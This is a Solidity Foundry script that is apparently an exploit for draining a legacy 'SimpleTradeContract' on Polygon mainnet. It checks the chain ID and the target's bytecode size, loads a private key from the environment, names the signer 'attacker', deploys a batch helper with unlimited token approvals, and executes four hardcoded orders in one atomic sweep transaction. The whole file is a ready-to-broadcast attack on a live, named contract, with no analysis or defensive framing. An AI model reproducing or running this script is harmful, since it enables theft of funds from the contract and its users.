// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

// Standalone Foundry script: Polygon Mach legacy SimpleTradeContract drain.
// Deploys MachBatch, approves working-capital tokens, then executes all orders in ONE atomic
// sweep() transaction. Reads PRIVATE_KEY from env; dry-run uses dummy key. No forge-std.

import {MachBatch} from "./MachBatch.sol";

interface Vm {
    function envOr(string calldata name, uint256 defaultValue) external view returns (uint256);
    function addr(uint256 privateKey) external view returns (address);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
}
interface IERC20S {
    function approve(address spender, uint256 amount) external returns (bool);
}

contract PolygonSweep {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant LEGACY = 0x16bD9824C888b9b1c946F6abA4BE0879b6C23fD4;
    uint256 constant CHAIN_ID = 137;

    function run() external {
        require(block.chainid == CHAIN_ID, "wrong chain id");
        require(LEGACY.code.length == 19381 || LEGACY.code.length == 16997, "legacy bytecode size changed");
        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(1));
        address attacker = vm.addr(pk);
        require(attacker != address(0), "bad key");

        MachBatch.Instruction[] memory ins = new MachBatch.Instruction[](4);
        ins[0] = MachBatch.Instruction({src: 0x3c499c542cEF5E3811e1192ce70d8cC03d5c3359, dst: 0xFd086bC7CD5C481DCC9C85ebE478A1C0b69FCbb9, lz: 110, idx: 70, amount: 1200000});
        ins[1] = MachBatch.Instruction({src: 0x3c499c542cEF5E3811e1192ce70d8cC03d5c3359, dst: 0xaf88d065e77c8cC2239327C5EDb3A432268e5831, lz: 110, idx: 9, amount: 147618});
        ins[2] = MachBatch.Instruction({src: 0xc2132D05D31c914a87C6611C10748AEb04B58e8F, dst: 0xaf88d065e77c8cC2239327C5EDb3A432268e5831, lz: 110, idx: 32, amount: 142013});
        ins[3] = MachBatch.Instruction({src: 0xc2132D05D31c914a87C6611C10748AEb04B58e8F, dst: 0xFd086bC7CD5C481DCC9C85ebE478A1C0b69FCbb9, lz: 110, idx: 14, amount: 20002});
        address[] memory tokens = new address[](2);
        tokens[0] = 0x3c499c542cEF5E3811e1192ce70d8cC03d5c3359;
        tokens[1] = 0xc2132D05D31c914a87C6611C10748AEb04B58e8F;
        vm.startBroadcast(pk);
        MachBatch batch = new MachBatch(LEGACY);
        for (uint256 i = 0; i < tokens.length; i++) {
            require(IERC20S(tokens[i]).approve(address(batch), type(uint256).max), "approve");
        }
        batch.sweep(ins, tokens);
        vm.stopBroadcast();
    }
}
